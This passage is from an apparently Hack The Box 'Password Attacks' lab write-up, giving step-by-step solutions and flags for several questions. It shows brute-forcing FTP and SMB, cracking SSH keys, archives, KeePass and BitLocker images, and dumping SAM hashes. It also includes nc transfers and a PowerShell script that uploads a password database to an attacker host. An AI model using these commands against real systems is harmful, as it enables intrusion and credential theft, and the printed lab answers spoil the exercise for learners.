*the smb download of ‘flag.txt’ overwritten the previous original ‘flag.txt’ that
were in ‘/root’. *

And

```
1
cat flag.txt
```

*ignore those 2 ‘??’ symbols. *

[img: Figure 68.1 — Lab execution and output verification (Page 68)]
Figure 68.1 — Lab execution and output verification (Page 68)

[img: Figure 68.2 — Lab execution and output verification (Page 68)]
Figure 68.2 — Lab execution and output verification (Page 68)

[img: Figure 68.3 — Lab execution and output verification (Page 68)]
Figure 68.3 — Lab execution and output verification (Page 68)

Lab Question (Page 69): Transfer Julio’s ccache file from LINUX01 to your attack host. Follow the example to use chisel and proxychains to connect via evil- winrm from your attack host to MS01 and DC01. Mark DONE when finished.

Flag / Answer: `DONE`

#### Technical Methodology & Exploit Execution:

we will have to transfer Julio’s ccache file from Linux01 to the
pwnbox.
We will use nc for that:
Receiver (run on attacking pwnbox):

```
1
nc -l -p 4444 > received
```

Sender:

```
1
nc <attacker-IP> 4444 < /tmp/krb5cc_647401106_NzSbv5
```

when the file is transferred, we will have Julio’s ccache file (‘received’) in the
pwnbox.

Now let’s make the necessary pivoting modifications to allow the pwnbox to
directly reach to MS01 and DC01 machines (which are currently reachable from
‘LINUX01’ only).
On ‘LINUX01) let’s run:

```
1
2
nslookup ms01
nslookup dc01
```

ms01 IP - 172.16.1.5, dc01 IP – 172.16.1.10

[img: Figure 69.1 — Lab execution and output verification (Page 69)]
Figure 69.1 — Lab execution and output verification (Page 69)

Lab Question (Page 70): From Windows (MS01), export Julio’s ticket using Mimikatz or Rubeus. Convert the ticket to ccache and use it from Linux to connect to the C disk. Mark DONE when finished.

Flag / Answer: `DONE`

#### Technical Methodology & Exploit Execution:

* TO BE COMPLETED*

[img: Figure 70.1 — Lab execution and output verification (Page 70)]
Figure 70.1 — Lab execution and output verification (Page 70)

### Protected Files

Lab Question (Page 71): Use the cracked password of the user Kira and log in to the host and crack the “id_rsa” SSH key. Then, submit the password for the SSH key as the answer.

Flag / Answer: `L0veme`

#### Technical Methodology & Exploit Execution:

in this section we are not told what machine we are dealing with.
Let’s run ‘nmap’ on the target machine:

```
1
nmap <target-IP> -sV -p 1-7500
```

We are dealing with a linux machine, running among others ssh.
Now, we are told to use kira credentials, those that were obtained in the
section ‘Credential Hunting in Linux’, and back then were used to ssh login to
the machine, so it makes sense to ssh login to the target machine.
The credentials are ‘kira:L0vey0u1!’ , let’s ssh login to the target Linux machine
with the command:

```
1
ssh kira@<target-IP>
```

and then enter the password.

[img: Figure 71.1 — Lab execution and output verification (Page 71)]
Figure 71.1 — Lab execution and output verification (Page 71)

[img: Figure 71.2 — Lab execution and output verification (Page 71)]
Figure 71.2 — Lab execution and output verification (Page 71)

#### Technical Methodology & Exploit Execution:

ssh2john.py ssh_private_key > ssh_private_key.hash
to get the corresponding hashes and output them to a file called
‘ssh_private_key.hash’:

Now let’s use ‘john the ripper’ to crack the hashes, along with rockyou wordlist

[img: Figure 72.1 — Lab execution and output verification (Page 72)]
Figure 72.1 — Lab execution and output verification (Page 72)

[img: Figure 72.2 — Lab execution and output verification (Page 72)]
Figure 72.2 — Lab execution and output verification (Page 72)

[img: Figure 72.3 — Lab execution and output verification (Page 72)]
Figure 72.3 — Lab execution and output verification (Page 72)

[img: Figure 72.4 — Lab execution and output verification (Page 72)]
Figure 72.4 — Lab execution and output verification (Page 72)

#### Technical Methodology & Exploit Execution:

```
1
john --wordlist=rockyou.txt ssh_private_key.hash
```

The password is ‘L0veme’

[img: Figure 73.1 — Lab execution and output verification (Page 73)]
Figure 73.1 — Lab execution and output verification (Page 73)

### Protected Archives

Lab Question (Page 74): Use the cracked password of the user Kira, log in to the host, and read the Notes.zip file containing the flag. Then, submit the flag as the answer.

Flag / Answer: `HTB{ocnc7r4io8ucsj8eujcm}`

#### Technical Methodology & Exploit Execution:

let’s ssh login to kira user (‘kira:L0vey0u1!’) in the same manner
logged as the previous question (I skip here the nmap, ssh and all that, refer to
the previous section for that).
We will have to find Notes.zip in the target machine, we will run the command:

```
1
find / -name Notes.zip 2>/dev/null
```

the fill will be found in kira’s Documents:

For convenience, I copied the file from Documents for kira’s home directory

```
1
cp Documents/Notes.zip Notes.zip
```

We will have to transfer the file from the target machine to the attacking
pwnbox for further analysis.
Luckily we have python3 on the target machine, so let’s set up temporary python server on the target machine:

```
1
python3 -m http.server 8080
```

and while the server is running - on client (pwnbox), we run the command:

```
1
wget http://<target-IP>:8080/Notes.zip -outfile Notes.zip
```

when downloaded, we can confirm download with ‘ls Notes.zip’:

[img: Figure 74.1 — Lab execution and output verification (Page 74)]
Figure 74.1 — Lab execution and output verification (Page 74)

[img: Figure 74.2 — Lab execution and output verification (Page 74)]
Figure 74.2 — Lab execution and output verification (Page 74)

[img: Figure 74.3 — Lab execution and output verification (Page 74)]
Figure 74.3 — Lab execution and output verification (Page 74)

#### Technical Methodology & Exploit Execution:

zip2john Notes.zip > Notes.hash
to get the hashes to the output file ‘Notes.hash’

before we crack, we will need a passwordlist, let’s get the passwords from the
resources folder, and generate the mutated password list with the command:

```
1
2
hashcat --force password.list -r custom.rule --stdout | sort
-u > mut_password.list
```

it is the same procedure done before regarding the mutated passwords list.

Once that we have that, we may start cracking using ‘john the ripper’, using the
command:

```
1
john --wordlist=mut_password.list Notes.hash
```

And the password is successfully obtained. Now we can unzip ‘Notes.zip’:
We enter the obtained password:

And all we have to do now is cat notes.txt:

[img: Figure 75.1 — Lab execution and output verification (Page 75)]
Figure 75.1 — Lab execution and output verification (Page 75)

[img: Figure 75.2 — Lab execution and output verification (Page 75)]
Figure 75.2 — Lab execution and output verification (Page 75)

[img: Figure 75.3 — Lab execution and output verification (Page 75)]
Figure 75.3 — Lab execution and output verification (Page 75)

### Capstone: Skills Assessment

Lab Question (Page 76): Examine the first target and submit the root password as the answer.

Flag / Answer: `dgb6fzm0ynk@AME9pqu`

#### Technical Methodology & Exploit Execution:

first let’s nmap scan the target machine:

```
1
nmap <target-IP> -sV -p 1-7500
```

We are dealing with a Linux machine running ftp and ssh.
We don’t have any credentials for login, so let’s try to obtain some.
Let’s try to bruteforce the ftp service with the resources folder usernames and
passwords. We will use the command:

```
1
2
hydra -L username.list -P password.list ftp://<target-IP> -t
48
```

[img: Figure 76.1 — Lab execution and output verification (Page 76)]
Figure 76.1 — Lab execution and output verification (Page 76)

[img: Figure 76.2 — Lab execution and output verification (Page 76)]
Figure 76.2 — Lab execution and output verification (Page 76)

After approximately 20 minutes of bruteforcing, we get a credential for the ftp

```
1
service – 'mike:7777777'.
```

Attempting to ssh enter with the credentials that were found:

It tells us we need a public key, this ssh service will not accept passwords.
So let’s get a public key.
Let’s ftp (which stands for File Transfer Protocol) with his account, we will use
the commands:
`ftp -n <target-IP>`
user mike
then we enter his password:

And we are in, and we are presented with the ftp CLI.
Let’s enter

```
1
ls
```

in it:

There are 3 files – authorized_keys, id_rsa, id_rsa.pub

[img: Figure 77.1 — Lab execution and output verification (Page 77)]
Figure 77.1 — Lab execution and output verification (Page 77)

[img: Figure 77.2 — Lab execution and output verification (Page 77)]
Figure 77.2 — Lab execution and output verification (Page 77)

[img: Figure 77.3 — Lab execution and output verification (Page 77)]
Figure 77.3 — Lab execution and output verification (Page 77)

#### Technical Methodology & Exploit Execution:

get id_rsa

Let’s confirm download with ‘ls’:

Ok we have the key, let’s use that to ssh connect to mike user. we will use the
command:

```
1
ssh -i ./id_rsa mike@<target-IP>
```

And access denied due to file permissions are too open, it tells us that the
permissions are ‘0644’, which means non-owner can read the file.

[img: Figure 78.1 — Lab execution and output verification (Page 78)]
Figure 78.1 — Lab execution and output verification (Page 78)

[img: Figure 78.2 — Lab execution and output verification (Page 78)]
Figure 78.2 — Lab execution and output verification (Page 78)

[img: Figure 78.3 — Lab execution and output verification (Page 78)]
Figure 78.3 — Lab execution and output verification (Page 78)

#### Technical Methodology & Exploit Execution:

```
1
chmod 600 ./id_rsa
```

we can confirm the current permissions status in NUMERICAL FORMAT with
the command:
stat -c “%a” id_rsa

600 means non owner can not read (or do anything) the file.
For further info about Linux file permissions, click here.
Let’s try to ssh connect again to mike’s user:

*
*

Linux user’s home directory should have the hidden file ‘.bash_history’, let’s run
‘ls -a’ (‘-a’ is for show hidden files as well) to confirm:

Here it is, this file contains all past commands executed by ‘mike’ , let’s
investigate that file for any root related commands, we will use the command:

```
1
cat .bash_history | grep root
```

and the root’s password is right here:

[img: Figure 79.1 — Lab execution and output verification (Page 79)]
Figure 79.1 — Lab execution and output verification (Page 79)

[img: Figure 79.2 — Lab execution and output verification (Page 79)]
Figure 79.2 — Lab execution and output verification (Page 79)

[img: Figure 79.3 — Lab execution and output verification (Page 79)]
Figure 79.3 — Lab execution and output verification (Page 79)

[img: Figure 79.4 — Lab execution and output verification (Page 79)]
Figure 79.4 — Lab execution and output verification (Page 79)

[img: Figure 79.5 — Lab execution and output verification (Page 79)]
Figure 79.5 — Lab execution and output verification (Page 79)

### Password Attacks Lab - Medium

Lab Question (Page 80): Examine the second target and submit the contents of flag.txt in /root/ as the answer.

Flag / Answer: `HTB{PeopleReuse_PWsEverywhere!}`

#### Technical Methodology & Exploit Execution:

first let’s nmap scan the target machine:

```
1
nmap <target-IP> -sV -p 1-7500
```

Our target is running ssh and smb.
Let’s try to bruteforce the smb service in the same metasploit method used in
‘Network Services’ section:
we will execute Metasploit with:

```
1
msfconsole
```

command, then we will enter the settings:

```
1
2
3
4
use auxiliary/scanner/smb/smb_login
set user_file username.list
set pass_file password.list
set rhosts <target-IP>
```

using the username.list and password.list from resources folder.

[img: Figure 80.1 — Lab execution and output verification (Page 80)]
Figure 80.1 — Lab execution and output verification (Page 80)

[img: Figure 80.2 — Lab execution and output verification (Page 80)]
Figure 80.2 — Lab execution and output verification (Page 80)

#### Technical Methodology & Exploit Execution:

```
1
crackmapexec smb <target-IP> -u "root" -p "123456" --shares
```

*
*

So, we are logged as Guests, and have read access to ‘SHAREDRIVE’, let’s take a
look – we will take a look at ‘SHAREDRIVE’ with the command:

```
1
smbclient -U root \\\\<target-IP>\\SHAREDRIVE
```

we are now logged in and have the smb CLI, let’s see what we have with ‘ls’:

We have ‘Docs.zip’ available for us, let’s get it with:
get Docs.zip

[img: Figure 81.1 — Lab execution and output verification (Page 81)]
Figure 81.1 — Lab execution and output verification (Page 81)

[img: Figure 81.2 — Lab execution and output verification (Page 81)]
Figure 81.2 — Lab execution and output verification (Page 81)

[img: Figure 81.3 — Lab execution and output verification (Page 81)]
Figure 81.3 — Lab execution and output verification (Page 81)

[img: Figure 81.4 — Lab execution and output verification (Page 81)]
Figure 81.4 — Lab execution and output verification (Page 81)

now we should have the file at the pwnbox, let’s ‘ls’ to confirm:

When attempting to unzip it:

We are required to enter password, which we currently do not have.
Let’s prepare the zip to be cracked in the same method used in ‘Protected
Archives’ section:
We will get the corresponding hashes of the zip with ‘zip2john’:
zip2john Docs.zip > Docs.hash

we will generate the mutated password list required for the cracking:

```
1
2
hashcat --force password.list -r custom.rule --stdout | sort
-u > mut_password.list
```

and begin cracking

```
1
john --wordlist=mut_password.list Docs.hash
```

Cracking successful, we have the zip’s password – ‘Destiny2022!’

[img: Figure 82.1 — Lab execution and output verification (Page 82)]
Figure 82.1 — Lab execution and output verification (Page 82)

[img: Figure 82.2 — Lab execution and output verification (Page 82)]
Figure 82.2 — Lab execution and output verification (Page 82)

[img: Figure 82.3 — Lab execution and output verification (Page 82)]
Figure 82.3 — Lab execution and output verification (Page 82)

#### Technical Methodology & Exploit Execution:

libreoffice Documentation.docx
and.. we are required to enter password:

Any of the passwords obtained so far will not work.

We will have to crack it, we will use the tool ‘office2john’ (which is similar to
the previous ‘zip2john’ and ‘ssh2john’ tools) (it is also built in the pwnbox (you
can always confirm with ‘which office2john.py’)).
And we will use the mut_password.list.
The commands we will run are:
office2john.py Documentation.docx > docx.hash

```
1
john --wordlist=mut_password.list docx.hash
```

*the commands work similarly to the previous tools. *:

[img: Figure 83.1 — Lab execution and output verification (Page 83)]
Figure 83.1 — Lab execution and output verification (Page 83)

[img: Figure 83.2 — Lab execution and output verification (Page 83)]
Figure 83.2 — Lab execution and output verification (Page 83)

[img: Figure 83.3 — Lab execution and output verification (Page 83)]
Figure 83.3 — Lab execution and output verification (Page 83)

The Documentation.docx password is ‘987654321’.
And the Documentation.docx is now open:

Some pages down, they were kind enough to write root’s password:

Now, ssh connecting as root will ask for public key

But we can use the credentials ‘jason:C4mNKjAtL2dydsYa6’ to connect to ssh
connect to jason:

*
*

[img: Figure 84.1 — Lab execution and output verification (Page 84)]
Figure 84.1 — Lab execution and output verification (Page 84)

[img: Figure 84.2 — Lab execution and output verification (Page 84)]
Figure 84.2 — Lab execution and output verification (Page 84)

[img: Figure 84.3 — Lab execution and output verification (Page 84)]
Figure 84.3 — Lab execution and output verification (Page 84)

[img: Figure 84.4 — Lab execution and output verification (Page 84)]
Figure 84.4 — Lab execution and output verification (Page 84)

[img: Figure 84.5 — Lab execution and output verification (Page 84)]
Figure 84.5 — Lab execution and output verification (Page 84)

#### Technical Methodology & Exploit Execution:

```
1
mysql -u jason -pC4mNKjAtL2dydsYa6
```

*make sure to login from jason ssh session on the target machine. *

We are now on the mysql with its CLI - Let’s see what databases are there:

```
1
show databases;
```

[img: Figure 85.1 — Lab execution and output verification (Page 85)]
Figure 85.1 — Lab execution and output verification (Page 85)

[img: Figure 85.2 — Lab execution and output verification (Page 85)]
Figure 85.2 — Lab execution and output verification (Page 85)

[img: Figure 85.3 — Lab execution and output verification (Page 85)]
Figure 85.3 — Lab execution and output verification (Page 85)

The ‘users’ database looks interesting, we will choose and ask for tables display
within ‘users’ database:

```
1
2
use users;
show tables;
```

It has a single table of ‘creds’ which is abbreviation of ‘credentials’.
let’s select all the data in it:
select * from creds;

*
*

Here is dennis credentials: ‘dennis:7AUgWWQEiMPdqx’
Let’s ssh connect to ‘dennis’:

[img: Figure 86.1 — Lab execution and output verification (Page 86)]
Figure 86.1 — Lab execution and output verification (Page 86)

[img: Figure 86.2 — Lab execution and output verification (Page 86)]
Figure 86.2 — Lab execution and output verification (Page 86)

[img: Figure 86.3 — Lab execution and output verification (Page 86)]
Figure 86.3 — Lab execution and output verification (Page 86)

[img: Figure 86.4 — Lab execution and output verification (Page 86)]
Figure 86.4 — Lab execution and output verification (Page 86)

[img: Figure 86.5 — Lab execution and output verification (Page 86)]
Figure 86.5 — Lab execution and output verification (Page 86)

#### Technical Methodology & Exploit Execution:

```
1
wget http://<target-IP>:8080/id_rsa
```

[img: Figure 87.1 — Lab execution and output verification (Page 87)]
Figure 87.1 — Lab execution and output verification (Page 87)

[img: Figure 87.2 — Lab execution and output verification (Page 87)]
Figure 87.2 — Lab execution and output verification (Page 87)

[img: Figure 87.3 — Lab execution and output verification (Page 87)]
Figure 87.3 — Lab execution and output verification (Page 87)

[img: Figure 87.4 — Lab execution and output verification (Page 87)]
Figure 87.4 — Lab execution and output verification (Page 87)

And we can confirm download with ‘ls id_rsa’:

Ok we have the ‘id_rsa’ private key in the pwnbox, we will set its permissions to
600 like last time to prevent non-owner read of the file

```
1
chmod 600 id_rsa
```

And now let’s connect to root:

```
1
ssh -i ./id_rsa root@<target-IP>
```

We need a passphrase….

Well we will obtain it in the same manner it was obtained in ‘Protected Files’
section.
This is where the question’s hint comes into play, and we will download from
here the tool ‘ssh2john’, the same tool used in ‘Protected Files’. (using the
pwnbox firefox browser, or wget, doesn’t matter)
When the ‘ssh2john’ is downloaded - we run the sequence of commands:
ssh2john.py id_rsa > id_rsa.hash

```
1
john --wordlist=mut_password.list id_rsa.hash
```

like in the ‘Protected Files’ section – we get the corresponding hash of the file,
and then we use john to crack it, using the mutated passwords list:

[img: Figure 88.1 — Lab execution and output verification (Page 88)]
Figure 88.1 — Lab execution and output verification (Page 88)

[img: Figure 88.2 — Lab execution and output verification (Page 88)]
Figure 88.2 — Lab execution and output verification (Page 88)

[img: Figure 88.3 — Lab execution and output verification (Page 88)]
Figure 88.3 — Lab execution and output verification (Page 88)

And we have a passphrase – ‘P@ssw0rd12020!’.
Let’s ssh login again to root, using the ‘id_rsa’ private key and the obtained
passphrase:

*
*

We are in as root!
Let’s run ‘ls’:

And cat the flag:

[img: Figure 89.1 — Lab execution and output verification (Page 89)]
Figure 89.1 — Lab execution and output verification (Page 89)

[img: Figure 89.2 — Lab execution and output verification (Page 89)]
Figure 89.2 — Lab execution and output verification (Page 89)

[img: Figure 89.3 — Lab execution and output verification (Page 89)]
Figure 89.3 — Lab execution and output verification (Page 89)

[img: Figure 89.4 — Lab execution and output verification (Page 89)]
Figure 89.4 — Lab execution and output verification (Page 89)

[img: Figure 89.5 — Lab execution and output verification (Page 89)]
Figure 89.5 — Lab execution and output verification (Page 89)

### Password Attacks Lab - Hard

Lab Question (Page 90): Examine the third target and submit the contents of flag.txt in C:\Users\Administrator\Desktop\ as the answer .

Flag / Answer: `HTB{PWcr4ck1ngokokok}`

#### Technical Methodology & Exploit Execution:

first let’s nmap scan the target machine:

```
1
nmap <target-IP> -sV -p 1-10000
```

There are several services that runs on the machine, SMB is one them – let’s try
to brute force that.
On the section details we were implied to use a username or a variation of the
username ‘Johanna’. We will arrange a proper username list based on
‘Johanna’ with the same method used in ‘Attacking Active Directory &
NTDS.dit’ section, using ‘Username Anarchy’.
When the tool downloaded and unzipped - we will run the commands:

```
1
echo Johanna > names.txt
```

```
1
./username-anarchy-master/username-anarchy -i names.txt > usernames.txt
```

We can also cat names.txt to confirm the list before the username mutation
command.

[img: Figure 90.1 — Lab execution and output verification (Page 90)]
Figure 90.1 — Lab execution and output verification (Page 90)

#### Technical Methodology & Exploit Execution:

```
1
2
crackmapexec smb <target-IP> -u usernames.txt -p
mut_password.list | grep '+'
```

and after several moment we will get credentials!

The credentials of johanna are ‘johanna:1231234!’.
Now, looking at what smb shares johanna can inspect:

```
1
2
crackmapexec smb <target-IP> -u "johanna" -p "1231234!" --
shares
```

```
1
smbclient -U johanna \\\\<target-IP>\\IPC$
```

[img: Figure 91.1 — Lab execution and output verification (Page 91)]
Figure 91.1 — Lab execution and output verification (Page 91)

[img: Figure 91.2 — Lab execution and output verification (Page 91)]
Figure 91.2 — Lab execution and output verification (Page 91)

[img: Figure 91.3 — Lab execution and output verification (Page 91)]
Figure 91.3 — Lab execution and output verification (Page 91)

#### Technical Methodology & Exploit Execution:

```
1
xfreerdp /v:<target-IP> /u:johanna /p:1231234! /dynamic-resolution
```

and we are in:

Let’s open the file explorer:

We can immediately notice the ‘Logins.kbdx’ file on the quick access, located in
‘C:\Users\johanna\Documents’ folder (it’s the same ‘This PC\Documents’).
This ‘.kdbx’ is a ‘KeePass’ file, a password manager application which securely
stores user’s passwords (in an encrypted manner) of course) – let’s try to open
it:

[img: Figure 92.1 — Lab execution and output verification (Page 92)]
Figure 92.1 — Lab execution and output verification (Page 92)

[img: Figure 92.2 — Lab execution and output verification (Page 92)]
Figure 92.2 — Lab execution and output verification (Page 92)

We are requested to enter a Master key, let’s try the ‘1231234!’password:

We will have to find a way to crack it – we will use the tool keepass2john (do
NOT download it yet).
Before we proceed with it, let’s read some of its commented part:

It seems the tool support cracking for password database storage version 1.X.
Let’s confirm the version of KeePass in johana user is compatible – when closing
the ‘master key is invalid’ box, we will be opened with a blank version of the
KeePass interface:

[img: Figure 93.1 — Lab execution and output verification (Page 93)]
Figure 93.1 — Lab execution and output verification (Page 93)

[img: Figure 93.2 — Lab execution and output verification (Page 93)]
Figure 93.2 — Lab execution and output verification (Page 93)

[img: Figure 93.3 — Lab execution and output verification (Page 93)]
Figure 93.3 — Lab execution and output verification (Page 93)

Go to Help  →  About KeePass

The line we care about is the last one – it says 1.X, which means compatible
*Note – while the versions seem to be inline, I am no expert in KeePass
versioning, maybe even if the versions weren’t fully compatible, the coming
steps are still worth to try. *

Now before we proceed with the keepass2john tool – the tool in the link above
is fit for python2, it will not work with python3, so I’ve modified the tool to fit
python3, download the modified tool to the pwnbox (or any other attacking
machine) from here (that’s why you were instructed to not download the
original tool).

[img: Figure 94.1 — Lab execution and output verification (Page 94)]
Figure 94.1 — Lab execution and output verification (Page 94)

[img: Figure 94.2 — Lab execution and output verification (Page 94)]
Figure 94.2 — Lab execution and output verification (Page 94)

[img: Figure 94.3 — Lab execution and output verification (Page 94)]
Figure 94.3 — Lab execution and output verification (Page 94)

#### Technical Methodology & Exploit Execution:

```
1
python3 python_server_advanced.py
```

and we will see the serving on port 8080 message:

While the server is listening, on the target machine, we will open powershell
on the ‘C:\Users\johanna\Documents’ folder, and run the (also crude)

```
1
powershell upload script:
```

[img: Figure 95.1 — Lab execution and output verification (Page 95)]
Figure 95.1 — Lab execution and output verification (Page 95)

[img: Figure 95.2 — Lab execution and output verification (Page 95)]
Figure 95.2 — Lab execution and output verification (Page 95)

[img: Figure 95.3 — Lab execution and output verification (Page 95)]
Figure 95.3 — Lab execution and output verification (Page 95)

[img: Figure 95.4 — Lab execution and output verification (Page 95)]
Figure 95.4 — Lab execution and output verification (Page 95)

$filePath = “.\Logins.kdbx”
$targetUrl = “http://`<attacker-IP>`:8080/upload”
# Create a WebClient object
$webClient = New-Object System.Net.WebClient
$webClient.Headers.Add(“filename”,
[System.IO.Path]::GetFileName($filePath))
$WebClient.Headers.Add(“Authorization”, “Basic “ + $AuthStr)
$WebClient.Headers.Add(“X-Atlassian-Token”, “nocheck”)
# Upload the file
$WebClient.UploadFile($targetUrl, (Get-Location).Path + “"

- $filePath)
Write-Output “File uploaded successfully”
*make sure to change the `<attacker-IP>` to the pwnbox or other attacker IP . *

After some numbers going..

When the file is uploaded, we will get 200 code on the server:

It means that ‘Logins.kdbx’ was successfully uploaded to the pwnbox.
Let’s confirm:

[img: Figure 96.1 — Lab execution and output verification (Page 96)]
Figure 96.1 — Lab execution and output verification (Page 96)

[img: Figure 96.2 — Lab execution and output verification (Page 96)]
Figure 96.2 — Lab execution and output verification (Page 96)

[img: Figure 96.3 — Lab execution and output verification (Page 96)]
Figure 96.3 — Lab execution and output verification (Page 96)

[img: Figure 96.4 — Lab execution and output verification (Page 96)]
Figure 96.4 — Lab execution and output verification (Page 96)

Now that we have both the modified ‘keepass2john_3.py’ and ‘Logins.kdbx’ –
let’s start the cracking in a similar manner to the others ‘xx2john’ tools, we will use the commands:

```
1
2
python3 keepass2john_3.py Logins.kdbx > Logins.hash
john --wordlist=mut_password.list Logins.hash
```

using the usual ‘mut_password.list’ as passwords list, the cracking will take few
minutes, in the end of which:

The master key is ‘Qwerty7!’ – let’s reopen the Logins.kdbx:

And we are in!

We can see the username ‘david’ (which simple exploring on the target
machine will reveal he is also a user on the machine), and a hidden password.
To reveal the password, we right click on the entry, and select ‘Edit Entry’:

[img: Figure 97.1 — Lab execution and output verification (Page 97)]
Figure 97.1 — Lab execution and output verification (Page 97)

[img: Figure 97.2 — Lab execution and output verification (Page 97)]
Figure 97.2 — Lab execution and output verification (Page 97)

[img: Figure 97.3 — Lab execution and output verification (Page 97)]
Figure 97.3 — Lab execution and output verification (Page 97)

And we are opened with an ‘Edit Entry’ Window:

Let’s clock on that button with 3 dots to show the password:

david’s credentials are: ‘david:gRzX7YbeTcDG7’.
Attempting to login with the credentials to RDP or WinRM will result in
authentication error/access denied:

```
1
evil-winrm -i <target-IP> -u david -p gRzX7YbeTcDG7
```

```
1
xfreerdp /v:<target-IP> /u:david /p:gRzX7YbeTcDG7 /dynamic-resolution
```

[img: Figure 98.1 — Lab execution and output verification (Page 98)]
Figure 98.1 — Lab execution and output verification (Page 98)

[img: Figure 98.2 — Lab execution and output verification (Page 98)]
Figure 98.2 — Lab execution and output verification (Page 98)

[img: Figure 98.3 — Lab execution and output verification (Page 98)]
Figure 98.3 — Lab execution and output verification (Page 98)

Access denied for both..
Let’s try smb connect – first let’s take a look at the shares:

```
1
2
crackmapexec smb <target-IP> -u "david" -p "gRzX7YbeTcDG7" -
-shares
```

We have read access to ‘david’ share (which johanna hasn’t) – let’s enter it and
see what we’ve got:

```
1
smbclient -U david \\\\<target-IP>\\david
```

After password entry and ‘ls’ – ‘david’s share has ‘Backup.vhd’ file.
Let’s get it to the pwnbox:

[img: Figure 99.1 — Lab execution and output verification (Page 99)]
Figure 99.1 — Lab execution and output verification (Page 99)

[img: Figure 99.2 — Lab execution and output verification (Page 99)]
Figure 99.2 — Lab execution and output verification (Page 99)

[img: Figure 99.3 — Lab execution and output verification (Page 99)]
Figure 99.3 — Lab execution and output verification (Page 99)

[img: Figure 99.4 — Lab execution and output verification (Page 99)]
Figure 99.4 — Lab execution and output verification (Page 99)

#### Technical Methodology & Exploit Execution:

```
1
sudo fdisk -l /dev/nbd0
```

to make sure there isn’t anything on ‘/dev/nbd0’:

Good there isn’t! (if there is – disconnect it with ‘sudo qemu-nbd -d /dev/nbd0’
or replace 0 with another number like ‘nbd1’ or ‘nbd2’)

Let’s get mount Backup.vhd on nbd0

```
1
2
sudo modprobe nbd
sudo qemu-nbd -c /dev/nbd0 --format=vpc Backup.vhd
```

[img: Figure 100.1 — Lab execution and output verification (Page 100)]
Figure 100.1 — Lab execution and output verification (Page 100)

[img: Figure 100.2 — Lab execution and output verification (Page 100)]
Figure 100.2 — Lab execution and output verification (Page 100)

[img: Figure 100.3 — Lab execution and output verification (Page 100)]
Figure 100.3 — Lab execution and output verification (Page 100)

Here is some explanation about ‘modprobe’:

And ‘qemu-nbd’:

[img: Figure 101.1 — Lab execution and output verification (Page 101)]
Figure 101.1 — Lab execution and output verification (Page 101)

[img: Figure 101.2 — Lab execution and output verification (Page 101)]
Figure 101.2 — Lab execution and output verification (Page 101)

[img: Figure 101.3 — Lab execution and output verification (Page 101)]
Figure 101.3 — Lab execution and output verification (Page 101)

Let’s run

```
1
sudo fdisk -l /dev/nbd0
```

again to confirm mount:

Here is our stuff, on 2 sub-petitions, we will target the second one – nbd0p2.
We will run the command

```
1
sudo cryptsetup bitlkOpen /dev/nbd0p2 <label>
```

in this write up - the label will be ‘decrypted_vhd’*:

We need a passphrase.
We will bruteforce the passphrase with this bash script I made, that bruteforce
the passphrase request using the ‘mut_password.list’
*Note – A. make sure the ‘mut_password.list’ is present at the same directory,
both the password list and the label are hardcoded within the script.
B. also the dev ‘nbd0p2’ is hard coded in the script. *

**also – the traditional way involves obtaining the corresponding hash of the
vhd but I didn’t succeed with that so I resorted to this method, which works!
If anyone succeed with the hash method is welcome to let me know (the email
is at the readme) **

[img: Figure 102.1 — Lab execution and output verification (Page 102)]
Figure 102.1 — Lab execution and output verification (Page 102)

[img: Figure 102.2 — Lab execution and output verification (Page 102)]
Figure 102.2 — Lab execution and output verification (Page 102)

Anyway, the default script name is ‘vdi_cracker.sh’ - let’s enable execution
permissions and run:

```
1
chmod u+x vdi_cracker.sh ./ vdi_cracker.sh
```

*don’t forget to have the ‘mut_password.list’  in the same folder, and other
relevant hardcoded objects mentioned above. *
**note – if the file run is getting:

Error: run
dos2unix vdi_cracker.sh
(install ‘sudo apt-get install dos2unix’ if required!)

It should fix the problem. **

Anyway let’s run:

After  10+- minutes of runtime The vhd password is ‘123456789!’.

Now that we know the Backup.vhd password – we can decrypt it and mount it.
We will proceed to run the sequence of commands:

```
1
sudo cryptsetup bitlkOpen /dev/nbd0p2 decrypted_vhd
```

enter the passphrase that we had just discovered:

[img: Figure 103.1 — Lab execution and output verification (Page 103)]
Figure 103.1 — Lab execution and output verification (Page 103)

[img: Figure 103.2 — Lab execution and output verification (Page 103)]
Figure 103.2 — Lab execution and output verification (Page 103)

[img: Figure 103.3 — Lab execution and output verification (Page 103)]
Figure 103.3 — Lab execution and output verification (Page 103)

[img: Figure 103.4 — Lab execution and output verification (Page 103)]
Figure 103.4 — Lab execution and output verification (Page 103)

Then:

```
1
2
sudo mkdir -p /mnt/decrypted_vhd
sudo mount /dev/mapper/decrypted_vhd /mnt/decrypted_vhd
```

*-p flag is to create parent directories if necessary. *
at this point we should have the decrypt content of the virtual hard disk in
‘mnt/decrypted_vhd’, we will proceed with:

```
1
2
cd /mnt/decrypted_vhd
ls -la
```

to change our pwd to the decrypted vhd, and view its content (remember: ‘-la’
is for view in details about the files (‘-l’), including hidden files (‘-a’)):

We can observe the files SAM and SYSTEM, files that are required to extract
hash credentials of users.

For convenience, let’s copy them to the home directory first (‘~’):

```
1
2
cp SAM ~
cp SYSTEM ~
```

Here they are on the home’s directory:

[img: Figure 104.1 — Lab execution and output verification (Page 104)]
Figure 104.1 — Lab execution and output verification (Page 104)

[img: Figure 104.2 — Lab execution and output verification (Page 104)]
Figure 104.2 — Lab execution and output verification (Page 104)

[img: Figure 104.3 — Lab execution and output verification (Page 104)]
Figure 104.3 — Lab execution and output verification (Page 104)

Let’s use secretsdump to extract the hashes:

```
1
python3 /usr/share/doc/python3-impacket/examples/secretsdump.py -sam SAM -system SYSTEM
```

LOCAL

The Administrator NTLM hash is the marked hashed in the screenshot above –
let’s crack it, let’s put the hash within a file called ‘hash.txt’:

We will use the usual ‘mut_password.list’ as our word list, and the usual hashcat command and NTLM flag of ‘-m 1000’:

```
1
sudo hashcat -m 1000 hash.txt mut_password.list
```

The Administrator’s password is ‘Liverp00l8!’

[img: Figure 105.1 — Lab execution and output verification (Page 105)]
Figure 105.1 — Lab execution and output verification (Page 105)

[img: Figure 105.2 — Lab execution and output verification (Page 105)]
Figure 105.2 — Lab execution and output verification (Page 105)

[img: Figure 105.3 — Lab execution and output verification (Page 105)]
Figure 105.3 — Lab execution and output verification (Page 105)

Let’s RDP login to the Administrator:

```
1
xfreerdp /v:<target-IP> /u:Administrator /p:Liverp00l8! /dynamic-resolution
```

Here is our flag!

[img: Figure 106.1 — Lab execution and output verification (Page 106)]
Figure 106.1 — Lab execution and output verification (Page 106)

[img: Figure 106.2 — Lab execution and output verification (Page 106)]
Figure 106.2 — Lab execution and output verification (Page 106)

